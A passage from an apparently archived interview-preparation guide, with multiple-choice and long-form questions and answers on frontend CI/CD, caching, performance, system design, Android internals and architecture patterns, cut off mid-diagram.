JS bundles from modern build tools are content-hashed (`app.a3f9d2.js`). If the hash matches, the file is identical — safe to serve from cache indefinitely. The hash in the filename changes when content changes, prompting a fresh download. Cache First gives maximum performance for static assets.

---

## 5. CI/CD for Frontend

```mermaid
flowchart LR
    PR["Pull Request\n(Code pushed)"] --> LINT["Lint + Format\n(ESLint, Prettier)\nFail fast on style issues"] --> TEST["Test Suite\n(Jest, Vitest, RTL, Playwright)"] --> BUILD["Build\n(Webpack, Vite, Turbopack)\nBundle + optimize"] --> DEPLOY_PREV["Preview Deploy\n(Vercel/Netlify PR preview)\nReviewer tests live branch"] --> MERGE["Merge to Main"] --> DEPLOY_PROD["Production Deploy\n(CDN flush + blue-green swap)"]

    style LINT fill:#f59e0b,color:#fff
    style TEST fill:#0078D4,color:#fff
    style BUILD fill:#8b5cf6,color:#fff
    style DEPLOY_PREV fill:#22c55e,color:#fff
    style DEPLOY_PROD fill:#22c55e,color:#fff
```

**Q17: What is the purpose of a "preview deployment" in a frontend CI/CD pipeline?**
- A) Deploy to production without approval
- B) **Deploy a temporary live environment for each pull request so reviewers can test the feature in a browser before merge**
- C) Build the app without minification for debugging
- D) Deploy only to mobile devices

**Answer: B**
Preview (per-PR) deployments (Vercel, Netlify, Cloudflare Pages) give each branch a unique URL. Reviewers test the actual rendered feature without needing to run the project locally. Dramatically speeds up code review feedback loops.

---

**Q18: Why should environment variables containing secrets never be embedded in a frontend JavaScript bundle?**
- A) JavaScript can't read environment variables
- B) **Browser JS is sent to the client — anyone can open DevTools and read any value embedded in the bundle**
- C) It slows down the build
- D) Frontend frameworks don't support env vars

**Answer: B**
Frontend bundles are public. Any `REACT_APP_API_KEY` embedded in the bundle is visible to anyone who views source. Secrets should only exist on the server (API routes, BFF, cloud function). Frontend should only have non-secret configuration (public API URLs, feature flag keys).

---

## 6. Performance Optimization

**Q19: What is the difference between debouncing and throttling?**
- A) They are the same thing
- B) **Debounce delays execution until events stop for N ms; throttle allows at most one execution per N ms regardless**
- C) Debounce is for clicks; throttle is for scroll events
- D) Throttle fires once total; debounce fires repeatedly

**Answer: B**
Debounce: "wait for calm." Good for search input — don't call API until user pauses typing 300ms.
Throttle: "rate limit." Good for scroll handlers — allow max one call per 100ms even if scroll fires 1000x.

---

**Q20: What is the benefit of code splitting in web applications?**
- A) It makes the application code easier to read
- B) **It splits the JavaScript bundle into smaller chunks, loading only the code needed for the current route — reducing initial page load time**
- C) It removes dead code from the bundle
- D) It compresses HTML for faster TTFB

**Answer: B**
Code splitting (via dynamic `import()`, React.lazy, or route-level splitting in Next.js) allows the browser to load only the JS needed to render the current view. Route `/dashboard` doesn't need to download the admin settings code until the user navigates there.

---

**Q21: What is tree shaking and what module format is required?**
- A) Removing unused CSS classes — works with any format
- B) **Removing unused JavaScript exports at build time — requires ES Modules (`import/export`) syntax**
- C) Minifying code by renaming variables
- D) Splitting large components into smaller ones

**Answer: B**
Tree shaking relies on static analysis of ES Module import/export statements. If `utils.js` exports 50 functions but only `formatDate` is imported anywhere, a bundler (Rollup, Webpack, esbuild) eliminates the other 49. CommonJS `require()` is dynamic — bundler can't know what's used at compile time.

---

**Q22: What is a CDN and why does it improve web performance?**
- A) A Content Delivery Network that rewrites JavaScript code for optimization
- B) **A globally distributed network of servers that cache and serve static assets from the location closest to the user, reducing latency**
- C) A type of browser cache
- D) A server-side caching layer for databases

**Answer: B**
Without CDN: all users fetch from your origin server in one region — users in Tokyo wait for a round-trip to your US datacenter. With CDN: Tokyo users fetch from a Tokyo CDN edge node (cached copy) — milliseconds instead of hundreds of milliseconds.

---

**Q23: What HTTP cache headers control how long browsers and CDNs cache a response?**
- A) `X-Cache-Control` and `X-Expires`
- B) **`Cache-Control` (e.g., `max-age=3600, public`) and `ETag` for validation**
- C) `Content-Type` and `Last-Modified` only
- D) `Authorization` and `Vary`

**Answer: B**
`Cache-Control: max-age=31536000, immutable` — cache for 1 year, never revalidate (for fingerprinted assets).
`Cache-Control: no-cache` — revalidate with server every time (use ETag/Last-Modified for 304 responses).
`ETag` — server fingerprint; client sends `If-None-Match` header; server returns 304 if unchanged.

---

**Q24: What is Lazy Loading in the context of images?**
- A) Loading all images in a low-resolution format first
- B) **Deferring the loading of off-screen images until they're about to enter the viewport**
- C) Compressing images during load
- D) Pre-loading images before the user sees the page

**Answer: B**
Browser-native: `<img loading="lazy" src="...">`. Images below the fold don't load until the user scrolls near them. Reduces initial page payload and network usage significantly. `IntersectionObserver` API enables JavaScript-based lazy loading.

---

**Q25: What is the "Lighthouse" tool used for?**
- A) Deploying web applications to the cloud
- B) Managing CDN cache invalidation
- C) **Auditing web page performance, accessibility, SEO, and PWA compliance — built into Chrome DevTools**
- D) A/B testing framework

**Answer: C**
Lighthouse produces scores (0–100) for: Performance (Core Web Vitals), Accessibility (WCAG), Best Practices, SEO, and PWA checklist. Run via Chrome DevTools (Lighthouse tab) or `npm install -g lighthouse`. Essential for identifying performance regressions.

---

## 7. API Design & Caching

**Q26: What is the purpose of the HTTP `ETag` response header?**
- A) Encrypts the HTTP response
- B) Sets the response MIME type
- C) **Provides a unique version identifier for the resource; used for conditional requests (304 Not Modified) to avoid re-downloading unchanged content**
- D) Limits request rate

**Answer: C**
Server response: `ETag: "abc123"`. Next client request: `If-None-Match: "abc123"`. If content unchanged, server returns `304 Not Modified` with no body — saving bandwidth. Client uses its cached copy.

---

**Q27: What differentiates REST from GraphQL?**
- A) GraphQL only works with JavaScript; REST works with any language
- B) REST is always faster than GraphQL
- C) **REST has multiple endpoints (one per resource); GraphQL has a single endpoint where clients specify the exact fields needed in the query**
- D) REST requires JWT auth; GraphQL uses OAuth

**Answer: C**
REST: `GET /user/1` + `GET /orders?userId=1` — two requests, fixed response shape. May over-fetch (response includes unused fields) or under-fetch (need another request for related data). GraphQL: single `POST /graphql` where the client specifies exactly which fields to return — eliminates both over-fetch and under-fetch.

---

**Q28: What is the "stale-while-revalidate" cache strategy?**
- A) Return cached data only if it's not stale
- B) Always fetch fresh data; never use cache
- C) **Return cached (stale) data immediately for fast response, then fetch updated data in the background and update the cache for the next request**
- D) Cache data indefinitely with no revalidation

**Answer: C**
Best of both worlds: user gets instant response (even if slightly stale), while fresh data is fetched silently. Used by HTTP `Cache-Control: stale-while-revalidate=60`, React Query, SWR. Users see correct data on the next interaction.

---

**Q29: What are the main limitations of offset-based pagination?**
- A) It doesn't work with SQL databases
- B) **It becomes slow on large datasets (DB must scan N rows to reach offset) and produces duplicate/skipped rows when new items are inserted while paging**
- C) It doesn't support filtering
- D) It can't return the total count

**Answer: B**
`LIMIT 20 OFFSET 10000` — DB scans and discards 10,000 rows. Cursor pagination uses a WHERE clause on an indexed column: `WHERE id > 10000 LIMIT 20` — O(log N) via index. Also: if a new record is inserted at position 9,999, all subsequent pages shift by 1.

---

**Q30: What is rate limiting and why is it applied to frontend APIs?**
- A) Limits the file size of API responses
- B) **Limits the number of requests a client can make in a time window to prevent abuse, ensure fair use, and protect server resources**
- C) Limits the response time of API calls
- D) Restricts which HTTP methods an API can use

**Answer: B**
Without rate limiting, a malicious client (or bot) could call your API millions of times per second — exhausting server resources (DoS). Rate limiting returns `429 Too Many Requests` when the limit is exceeded. Frontend should implement retry with exponential backoff when it receives 429.

---

## 8. System Design HLD Concepts

### DNS — Domain Name System

```mermaid
flowchart LR
    BROWSER["Browser\nRequests: google.com"] --> RESOLVER["Recursive Resolver\n(ISP or Google 8.8.8.8)\nChecks its cache first"]
    RESOLVER -->|"Cache miss"| ROOT["Root Name Server\n(Knows TLD server locations)\n.com → .com TLD server"]
    ROOT --> TLD["TLD Name Server\n(.com TLD)\ngoogle.com → authoritative NS"]
    TLD --> AUTH["Authoritative Name Server\n(Google's DNS)\nReturns A record: 142.250.x.x"]
    AUTH --> RESOLVER
    RESOLVER -->|"Returns IP to browser\nCaches for TTL"| BROWSER

    style BROWSER fill:#0f172a,color:#fff
    style AUTH fill:#22c55e,color:#fff
```

**Q31: What is DNS caching and how does TTL affect it?**
- A) DNS cache stores HTML content
- B) **DNS responses are cached at resolver/OS/browser levels for TTL (Time-To-Live) seconds. Lower TTL = faster propagation of DNS changes; higher TTL = faster lookups (fewer DNS queries)**
- C) TTL is an HTTP header
- D) DNS cache is permanent until manually cleared

**Answer: B**
When you change your DNS A record, the old IP propagates through cached copies worldwide. TTL=300s means the old IP is cached for up to 5 minutes before resolvers re-query. Production DNS uses TTL=300-3600. Before planned infrastructure migration, lower TTL to 60s first.

---

### Proxy vs Reverse Proxy

**Q32: What is the difference between a forward proxy and a reverse proxy?**
- A) They are the same — just terminology differences
- B) **Forward proxy sits in front of clients (hides clients from the internet). Reverse proxy sits in front of servers (hides servers from clients, handles load balancing, SSL termination, caching)**
- C) Forward proxy is for HTTP; reverse proxy is for HTTPS
- D) Reverse proxy requires authentication; forward proxy doesn't

**Answer: B**
- Forward proxy: client → proxy → internet. Client's IP is hidden from destination. Use: corporate filtering, VPNs, geo-restriction bypass.
- Reverse proxy: internet → proxy → servers. Server's real address is hidden. Use: load balancing (nginx), SSL termination, DDoS mitigation, caching (Varnish).

---

### Load Balancers

**Q33: What is the difference between Layer 4 and Layer 7 load balancing?**
- A) Layer 4 is faster; Layer 7 is more secure
- B) **Layer 4 (transport) routes based on IP/port — no content inspection. Layer 7 (application) routes based on HTTP headers, URL path, cookies — enabling content-aware routing**
- C) Layer 7 is only for WebSockets
- D) Layer 4 supports HTTPS; Layer 7 supports HTTP only

**Answer: B**
L4: Fast, low overhead, routes TCP/UDP by IP+port. Can't route `/api` differently from `/static`.
L7: Inspects HTTP content — can route `/api/*` to API servers and `/images/*` to CDN. Enables canary routing, A/B testing by header, sticky sessions by cookie.

---

**Q34: What is a "sticky session" in load balancing and why is it sometimes needed?**
- A) A session that cannot expire
- B) **A load balancer configuration that routes subsequent requests from the same client to the same server — needed when server-side session state is stored in memory (not shared)**
- C) A distributed session shared across all servers
- D) An encrypted session cookie

**Answer: B**
If `Server A` has user 1's session in memory, routing user 1's next request to `Server B` (no session) causes a login failure. Sticky sessions prevent this — but make horizontal scaling harder. Modern solution: externalize session to shared Redis store — then all servers can serve any request.

---

### Caching

**Q35: What is the difference between a cache hit and a cache miss, and how does a CDN use these concepts?**
- A) Hit means the cache is full; miss means empty
- B) **Hit: requested data found in cache — served immediately. Miss: not in cache — fetched from origin server, then stored in cache for future hits**
- C) Hit is a positive A/B test result; miss is neutral
- D) Miss triggers a database query; hit serves from memory only

**Answer: B**
CDN Cache Hit Ratio = hits / (hits + misses). Target 90%+ for static assets. First request after cache eviction is a miss (cache cold start) — origin serves it and CDN caches the response. Subsequent requests from anywhere near that CDN PoP are hits.

---

**Q36: What is the difference between Redis and Memcached?**
- A) Memcached supports persistence; Redis doesn't
- B) **Redis supports richer data structures (lists, sets, hashes, sorted sets, streams), optional persistence, pub/sub, scripting. Memcached is simpler key-value store optimized purely for in-memory caching**
- C) Redis is only for caching; Memcached supports SQL queries
- D) They are identical in capability

**Answer: B**
Memcached: Fast, simple, multi-threaded. Best for: pure caching of serialized objects.
Redis: Supports strings, hashes, lists, sets, sorted sets, streams, pub/sub. Supports persistence (RDB/AOF). Used for: caching, session store, distributed locks, leaderboards (sorted set), real-time messaging, rate limiting.

---

### Message Queues

**Q37: What is the role of a message queue (e.g., Kafka, RabbitMQ) in a distributed system?**
- A) It stores relational data between services
- B) **It decouples producers from consumers — producers publish messages without knowing consumers. Consumers process messages at their own pace. Enables async processing, load leveling, and retry.**
- C) It replaces the need for a database
- D) It handles HTTP load balancing

**Answer: B**
Without queue: Order Service calls Email Service synchronously — if Email Service is down, order fails. With queue: Order Service publishes `order.placed` event; Email Service consumes when ready. Queue absorbs traffic spikes (load leveling) — prevents cascading failures.

---

**Q38: What is the difference between Kafka and RabbitMQ?**
- A) Kafka is only for web apps; RabbitMQ is for mobile apps
- B) **Kafka is a distributed log — messages are retained for days/weeks and can be replayed. RabbitMQ is a traditional message broker — messages are removed from queue once consumed (task queue model)**
- C) RabbitMQ is faster for high-throughput streaming
- D) Kafka requires a database; RabbitMQ doesn't

**Answer: B**
Kafka: Consumer groups track offset in the log. Multiple consumers can replay the same messages independently. High throughput (millions of events/sec). Best for: event sourcing, data pipelines, audit logs, stream processing.
RabbitMQ: Flexible routing (exchanges), message acknowledgment, dead-letter queues. Best for: task queues, work distribution, reliable message delivery.

---

### Monolith vs Microservices

**Q39: When should you choose a monolithic architecture over microservices?**
- A) Never — microservices are always better
- B) **When the team is small, the domain is not well-understood, and the cost of distributed system complexity (network calls, service discovery, distributed tracing) outweighs the benefits**
- C) When the application handles more than 1,000 users
- D) Only for mobile applications

**Answer: B**
Martin Fowler: "Don't start with microservices." Begin as a modular monolith — understand the domain. Extract services when: independent deployment is needed, one part has different scaling needs, or team ownership boundaries are clear. Microservices add significant operational complexity (service mesh, distributed tracing, sagas, consistency).

---

**Q40: What is the CAP theorem and what does it mean for distributed database design?**
- A) A performance model for CPUs
- B) **A theorem stating a distributed system can guarantee at most two of three properties: Consistency (all nodes see same data), Availability (every request gets a response), Partition Tolerance (system continues despite network partitions)**
- C) A caching strategy
- D) A front-end architecture pattern

**Answer: B**
Since network partitions happen (P is unavoidable in distributed systems), you must choose: CP (Consistency + Partition tolerance — some requests fail during partition) or AP (Availability + Partition tolerance — stale data may be served during partition).

Examples: Zookeeper = CP; Cassandra = AP; traditional RDBMS in single node = CA (no partition tolerance).

---

## 9. Critical Rendering Path

**Q41: What is the Critical Rendering Path?**
- A) The set of JavaScript modules loaded at startup
- B) **The sequence of steps a browser takes to convert HTML, CSS, and JavaScript into pixels on screen: HTML parsing → DOM → CSSOM → Render Tree → Layout → Paint → Composite**
- C) The HTTP pipeline used by HTTP/2
- D) The algorithm Next.js uses for Static Site Generation

**Answer: B**

```mermaid
flowchart LR
    HTML["HTML\nParsed into DOM"] --> DOM
    CSS["CSS\nParsed into CSSOM"] --> CSSOM
    DOM --> RT["Render Tree\n(DOM + CSSOM merged)\nonly visible nodes"]
    CSSOM --> RT
    RT --> LAYOUT["Layout\n(Calculate size and position\nof each element)"]
    LAYOUT --> PAINT["Paint\n(Fill in pixels: color, text, images)"]
    PAINT --> COMPOSITE["Composite\n(Merge layers, GPU,\ndisplay to screen)"]

    style HTML fill:#0078D4,color:#fff
    style CSS fill:#8b5cf6,color:#fff
    style COMPOSITE fill:#22c55e,color:#fff
```

---

**Q42: What does "render-blocking" mean and what resources are render-blocking by default?**
- A) Resources that prevent JavaScript from running
- B) **Resources that pause the browser's rendering pipeline until they are downloaded and processed. CSS is render-blocking by default; JavaScript (without `async`/`defer`) is also render-blocking.**
- C) Images that slow down layout
- D) Third-party scripts that block API calls

**Answer: B**
- `<link rel="stylesheet">` — browser must download + parse CSS before building Render Tree. Move critical CSS inline; load non-critical CSS with `media="print"` + JS swap.
- `<script>` without `async`/`defer` — pauses HTML parsing. Solution: `async` (execute as soon as downloaded), `defer` (execute after DOM parsed), or move scripts to end of `<body>`.

---

## 10. State Management

**Q43: What problem does a state management library like Redux solve?**
- A) It makes API calls faster
- B) **It provides a centralized, predictable state store — solving "prop drilling" (passing state through many component layers) and enabling any component to access shared state directly**
- C) It replaces the need for a backend
- D) It manages CSS transitions

**Answer: B**
In a component tree 8 levels deep, passing data from root to a leaf through every intermediate component (even ones that don't need it) is "prop drilling." Redux/Zustand/Context + useReducer allows any component to subscribe to global state directly.

---

**Q44: What is the difference between React Context and Redux/Zustand for state management?**
- A) Context is for global state; Redux is for local state
- B) **Context is built-in and simpler — best for low-frequency global state (theme, auth). Redux/Zustand are better for high-frequency updates across many components — they avoid unnecessary re-renders through selective subscriptions.**
- C) Context causes XSS; Redux is secure
- D) They are identical in performance

**Answer: B**
Context re-renders ALL consumers when value changes — acceptable for auth or theme (changes rarely). For cart state that updates on every keystroke or a filter that changes on scroll, a selector-based store (Redux's `useSelector`, Zustand's auto-subscription) re-renders only components whose selected slice changed.

---

**Q45: What is "optimistic UI" and when is it appropriate?**
- A) A UI that assumes the server will fail and shows error states early
- B) **Updating the UI immediately as if the operation succeeded, before the server responds — then rolling back if the operation fails**
- C) Pre-fetching data before the user requests it
- D) Caching API responses indefinitely

**Answer: B**
Instagram "likes" turn red immediately when tapped — no waiting for server confirmation. If the API call fails, the heart color reverts. Best for: likes, follows, form submissions, reordering. Poor fit for: payments, data deletion, anything requiring strong consistency confirmation.

---

### Summary: Anti-patterns and Correct Approaches

| Anti-pattern | Correct Approach |
|---|---|
| Storing sensitive data in `localStorage` | Use `HttpOnly` cookies for tokens; `sessionStorage` for ephemeral, non-sensitive state |
| `SELECT *` in GraphQL equivalent (fetch all fields) | Define exact fields needed per query; use fragments |
| Polling every second for real-time data | Use WebSockets or SSE for true real-time updates |
| Inline styles for all component styling | CSS Modules, Styled Components, or utility classes (Tailwind) for maintainability |
| No error boundaries in React apps | Wrap sections in `<ErrorBoundary>` to prevent full app crash from component errors |
| Re-fetching all data on every render | Cache with React Query / SWR; use stale-while-revalidate |
| All state in Redux/global store | Prefer local component state; elevate only genuinely shared state |


---

<a id="document-005"></a>
## Source: `deduplication_original_backup_20260705_012106\Description-Questions2-Complete.md`

> Source content follows verbatim. The archived source is the canonical copy.

# Frontend & Android Interview Q&A — Complete Reference Guide

> Covers: Android Deep-Dive · System Design HLD · Frontend Architecture Patterns · TypeScript · BFF Pattern · RADIO Framework · SOLID Principles · Design Patterns · Observability

---

## Table of Contents

1. [Android Deep-Dive Q&A](#1-android-deep-dive-qa)
2. [System Design HLD Q&A](#2-system-design-hld-qa)
3. [Frontend Architecture Patterns](#3-frontend-architecture-patterns)
4. [TypeScript Advanced Q&A](#4-typescript-advanced-qa)
5. [BFF Pattern Deep-Dive](#5-bff-pattern-deep-dive)
6. [RADIO Framework Worked Example](#6-radio-framework-worked-example)
7. [SOLID Principles Q&A](#7-solid-principles-qa)
8. [Design Patterns Q&A](#8-design-patterns-qa)
9. [Observability & Monitoring](#9-observability--monitoring)
10. [Security Q&A](#10-security-qa)

---

## 1. Android Deep-Dive Q&A

### AIDL — Android Interface Definition Language

**Q1: What is AIDL and when do you need it?**

**Answer:**
AIDL (Android Interface Definition Language) defines the programming interface for Inter-Process Communication (IPC) between Android apps or between an app and a Service running in a different process. When you need two processes to communicate (e.g., a bound Service in a separate process serving multiple apps), AIDL auto-generates the Binder/Proxy boilerplate code that handles marshalling and unmarshalling of data across process boundaries.

Use AIDL when:
- Your Service runs in a separate process from the client (`android:process=":remote"`)
- Multiple apps need to communicate with your Service
- You need to expose a typed API (not just simple messages)

Don't use AIDL when:
- Service is in the same process → use standard Kotlin interfaces
- Only one-way data (no return value) → use Intent + `startService()`
- Simple IPC → use Messenger (wraps AIDL)

```mermaid
flowchart LR
    APP["Client App\n(Process A)"] -->|"Calls AIDL interface\n(appears local)"| PROXY["AIDL Proxy\n(generated by aidl compiler)\nMarshals parameters\ninto Parcel"]
    PROXY -->|"IPC via Binder\n(kernel)"| STUB["AIDL Stub\n(in Service process B)\nUnmarshals Parcel\nCalls real implementation"]
    STUB --> SERVICE["Your Service\nActual implementation"]

    style APP fill:#0f172a,color:#fff
    style PROXY fill:#8b5cf6,color:#fff
    style STUB fill:#8b5cf6,color:#fff
    style SERVICE fill:#22c55e,color:#fff
```

---

**Q2: What is ANR (Application Not Responding) and how do you prevent it?**

**Answer:**
ANR occurs when the main (UI) thread is blocked for more than:
- **5 seconds** for user input events (button tap waiting for response)
- **10 seconds** for BroadcastReceiver's `onReceive()` method

The OS shows "App not responding" dialog with options to Wait or Close App.

**Causes:**
- Network call on main thread
- File I/O on main thread  
- Long computation on main thread
- Waiting on a locked resource

**Prevention:**
- Move all I/O, network, heavy computation to background threads (Coroutines, WorkManager, ExecutorService)
- Use `StrictMode` during development — it detects main-thread violations
- Monitor ANR rate in Google Play Console
- Profile with Android Studio CPU Profiler

```mermaid
flowchart TD
    MAIN["Main Thread (UI)"] --> WRONG["❌ WRONG: Heavy work on main thread\nnewFixedThreadPool().execute()\nHTTP call on main thread\ndb.query() on main thread\n→ ANR after 5 seconds"]

    MAIN --> RIGHT["✓ RIGHT: Keep main thread free\nviewModelScope.launch(Dispatchers.IO) {\n  val result = api.fetchData() // background thread\n  withContext(Dispatchers.Main) {\n    updateUI(result) // back to main thread\n  }\n}"]

    style WRONG fill:#ef4444,color:#fff
    style RIGHT fill:#22c55e,color:#fff
```

---

**Q3: What is the Looper/Handler/MessageQueue architecture in Android?**

**Answer:**
Android's threading model is built around the Looper pattern:

```mermaid
flowchart LR
    THREAD["Thread\n(Main Thread has Looper by default\nBackground threads need: Looper.prepare())"] --> LOOPER["Looper\nRuns an infinite loop\nDequeues Messages from MessageQueue\nDispatches to Handler"]
    LOOPER --> MQ["MessageQueue\nFIFO queue of Messages + Runnables\nThread-safe"]
    MQ --> HANDLER["Handler\nAttached to a Looper/Thread\nhandler.post(Runnable)\nhandler.sendMessage(Message)\nTarget for delivered messages"]

    HANDLER -.->|"Delivered back to"| THREAD

    style LOOPER fill:#0078D4,color:#fff
    style MQ fill:#8b5cf6,color:#fff
    style HANDLER fill:#22c55e,color:#fff
```

**Why it matters:**
- `Handler(Looper.getMainLooper()).post { /* runs on UI thread */ }` — the classic way to update UI from a background thread
- `HandlerThread` — a convenience class that sets up a background thread with its own Looper
- Kotlin Coroutines (`withContext(Dispatchers.Main)`) internally use this mechanism

---

**Q4: What is the difference between `Serializable` and `Parcelable` in Android?**

| | Serializable | Parcelable |
|---|---|---|
| **Source** | Java standard library | Android-specific |
| **How it works** | Reflection-based — auto-discovers all fields | Manual implementation — you write `writeToParcel` and CREATOR |
| **Performance** | Slow (uses reflection, creates many temp objects) | Fast (no reflection, optimized for Android IPC) |
| **Ease of use** | Just add `implements Serializable` — zero code | `@Parcelize` annotation (Kotlin Android Extensions) — very easy now |
| **Best for** | Persistent storage (files, database), Java compatibility | Passing data between Activities via Intent, IPC between processes |
| **GC pressure** | High (reflection creates many temporary objects) | Low (writes directly to Parcel buffer) |

**Modern recommendation:** Use `@Parcelize` annotation — Kotlin compiler generates Parcelable implementation automatically.

---

**Q5: What is the ViewHolder pattern in RecyclerView and why is it important?**

**Answer:**
RecyclerView displays potentially thousands of items, but only ~10-20 are visible at once. The ViewHolder pattern eliminates repeated calls to `findViewById()` — one of the most expensive operations in Android (traverses the view tree).

```mermaid
flowchart LR
    WITHOUT["Without ViewHolder\nFor EVERY bind:\nfindViewById(R.id.title) // expensive tree walk\nfindViewById(R.id.subtitle) // expensive tree walk\nfindViewById(R.id.image) // expensive tree walk\n× 1000 items = 3000 tree traversals"] --> SLOW["Lag / jank\n< 60fps scrolling"]

    WITH["With ViewHolder\nonCreate: find views ONCE, store refs\nonBind: just use stored refs\nholder.titleView.text = item.title\nholder.imageView.setImageResource(item.icon)\nReuse ViewHolder as item scrolls off-screen"] --> FAST["60fps smooth scrolling"]

    style WITHOUT fill:#ef4444,color:#fff
    style WITH fill:#22c55e,color:#fff
    style SLOW fill:#ef4444,color:#fff
    style FAST fill:#22c55e,color:#fff
```

---

**Q6: What are the differences between `Activity`, `Fragment`, and `ViewModel` in Android?**

| | Activity | Fragment | ViewModel |
|---|---|---|---|
| **What is it** | A single focused user action; entry point for UI | Reusable UI component; nested inside Activity | Stores and manages UI-related data |
| **Owns** | UI lifecycle, window | Portion of UI within Activity | Data that should survive config changes |
| **Survives rotation** | No — recreated on rotation | No — recreated (unless retain state) | **Yes** — survives orientation change |
| **Has UI** | Yes | Yes | No — no UI; holds data and logic |
| **Use case** | Each screen or major entry point | Reusable UI sections (tabs, dialogs, lists) | Fetch/cache data; expose to Fragment/Activity |
| **Lifecycle** | `onCreate` → `onStart` → `onResume` → `onPause` → `onStop` → `onDestroy` | Mirrors Activity lifecycle + `onAttach`/`onDetach` | Created on first access; cleared on Activity/Fragment finish |

---

## 2. System Design HLD Q&A

### Data Centers & Servers

```mermaid
flowchart TD
    USER["User Request"] --> DNS["DNS Resolution\n(Domain → IP)"] --> LB["Load Balancer\n(Distributes traffic)"]
    LB --> WEB["Web Tier\n(Stateless servers)\nHorizontally scalable"]
    WEB --> CACHE["Cache Tier\n(Redis / Memcached)\nFast in-memory data"]
    WEB --> APP["Application Tier\n(Business Logic)"]
    APP --> CACHE
    APP --> DB_PRIMARY["Primary DB\n(Writes)"]
    DB_PRIMARY -->|"Replication"| DB_REPLICA["Replica DBs\n(Reads — scale horizontally)"]
    APP --> QUEUE["Message Queue\n(Async tasks)"]
    QUEUE --> WORKERS["Background Workers\n(Email, image resize, notifications)"]
    WEB --> CDN["CDN\n(Static assets)"]

    style LB fill:#0078D4,color:#fff
    style CACHE fill:#22c55e,color:#fff
    style CDN fill:#8b5cf6,color:#fff
    style QUEUE fill:#f59e0b,color:#fff
```

**Q7: Explain vertical scaling vs horizontal scaling.**

| | Vertical Scaling (Scale Up) | Horizontal Scaling (Scale Out) |
|---|---|---|
| **What** | Upgrade to bigger server (more CPU, RAM) | Add more servers |
| **Limit** | Physical hardware ceiling | Virtually unlimited |
| **Downtime** | Usually requires downtime | No downtime (rolling deploy) |
| **Cost** | Expensive at large scale | Commodity hardware |
| **Failure** | Single point of failure | Redundant — one server down = others serve |
| **Statefulness** | Easy — one box holds state | Hard — must externalize state (Redis, DB) |
| **Best for** | Databases (until sharding needed) | Web servers, API servers, workers |

---

**Q8: What is database sharding and when is it needed?**

**Answer:**
Sharding is horizontal partitioning of a database — distributing data across multiple database servers (shards), each holding a subset of the total data.

```mermaid
flowchart LR
    APP["Application"] -->|"userId % 3 = 0"| SHARD0["Shard 0\nUsers 0, 3, 6, 9..."]
    APP -->|"userId % 3 = 1"| SHARD1["Shard 1\nUsers 1, 4, 7, 10..."]
    APP -->|"userId % 3 = 2"| SHARD2["Shard 2\nUsers 2, 5, 8, 11..."]

    style APP fill:#0f172a,color:#fff
    style SHARD0 fill:#0078D4,color:#fff
    style SHARD1 fill:#22c55e,color:#fff
    style SHARD2 fill:#8b5cf6,color:#fff
```

**Sharding strategies:**
- **Range-based**: users A-M on shard 1; N-Z on shard 2. Simple but may create "hot" shards.
- **Hash-based**: `hash(userId) % N`. Uniform distribution; hard to re-shard.
- **Directory-based**: Lookup table maps key → shard. Flexible; lookup table is a bottleneck.

**Challenges:** Cross-shard joins are complex; shard key must be chosen wisely; rebalancing shards requires data migration.

---

**Q9: What is the N+1 query problem and how is it resolved?**

**Answer:**
N+1 occurs when fetching a list of N items, then making one additional query per item to fetch related data — totaling N+1 queries.

Example: Fetch 100 posts (1 query), then for each post fetch its author (100 queries) = 101 queries instead of 2.

**Solutions:**
1. **Eager loading** (JOINs or DataLoader) — fetch posts and authors in 2 queries; join in application
2. **GraphQL DataLoader** — batches all author requests into one query per request cycle
3. **ORM include/join**: `db.posts.findMany({ include: { author: true } })` — generates efficient JOIN

---

**Q10: What is eventual consistency and when is it acceptable?**

**Answer:**
In distributed systems, **strong consistency** guarantees all nodes see the same data simultaneously after a write. **Eventual consistency** allows nodes to temporarily diverge — they will converge to the same state *eventually* (in seconds/milliseconds after replication).

**Eventual consistency is acceptable when:**
- Social feeds (seeing a post 1 second late is fine)
- Product reviews (review appearing after 5 seconds is acceptable)
- Profile updates (avatar change propagating with small delay is fine)

**Strong consistency is required when:**
- Bank account balance (you should never see a stale balance after a transfer)
- Inventory reservation (two users can't buy the last item simultaneously)
- Authentication token validation (must be valid/revoked in real-time)

---

**Q11: What is an ElasticSearch / ELK stack and when would you use it?**

```mermaid
flowchart LR
    SOURCES["Application Logs\nMetrics\nEvents"] --> LOGSTASH["Logstash\n(Ingest + transform pipeline)\nFilter, parse, enrich"]
    SOURCES --> BEATS["Filebeat / Metricbeat\n(Lightweight shippers\nrun on each server)"]
    LOGSTASH --> ES["Elasticsearch\n(Distributed full-text search engine)\nJSON documents\nInverted index\nNear-real-time search"]
    BEATS --> ES
    ES --> KIBANA["Kibana\n(Visualization layer)\nDashboards, log search,\nalerts, anomaly detection"]

    style LOGSTASH fill:#f59e0b,color:#fff
    style ES fill:#22c55e,color:#fff
    style KIBANA fill:#0078D4,color:#fff
```

**When to use ElasticSearch:**
- Full-text search with relevance scoring (not possible with SQL LIKE)
- Log aggregation and analysis (ELK/EFK stack)
- Autocomplete / typeahead with fuzzy matching
- Analytics over large datasets in near-real-time

**When NOT to use ElasticSearch:**
- Primary database (no ACID transactions, no referential integrity)
- Simple CRUD — SQL is simpler
- Very small datasets — overhead not worth it

---

## 3. Frontend Architecture Patterns

**Q12: What is the key difference between MVVM and MVI?**

```mermaid
flowchart LR
    subgraph MVVM ["MVVM — Two-Way Binding"]
        V1["View"] <-->|"Observes / binds\n(can be complex)"| VM1["ViewModel"]
        VM1 <--> M1["Model"]
    end

    subgraph MVI ["MVI — Unidirectional Data Flow"]
        V2["View\n(renders State,\ndispatches Intents)"] -->|"User Intents\n(Click, Scroll, Type)"| M2["Model\n(State + Reducer)\nReducer: (State, Intent) → NewState"]
        M2 -->|"New State\n(immutable, single source of truth)"| V2
    end

    style VM1 fill:#0078D4,color:#fff
    style M2 fill:#22c55e,color:#fff
```

**Key difference:** MVVM allows ViewModel to modify View's state in multiple places (imperative updates). MVI enforces that all state changes go through a single Reducer function — making state transitions predictable and testable. MVI is essentially Redux for mobile.

---

**Q13: How does Clean Architecture enforce the Dependency Rule?**

**Answer:**

```mermaid
flowchart TD
    subgraph LAYERS ["Clean Architecture Layers (outer → inner)"]
        FRAMEWORK["Frameworks & Drivers\n(React, Express, SQLite, REST)"] 
        ADAPTER["Interface Adapters\n(Controllers, Presenters, ViewModels, Repositories Impl)"]
        USECASE["Application Business Rules\n(Use Cases / Interactors)"]
        ENTITY["Enterprise Business Rules\n(Entities — core domain models)"]
    end

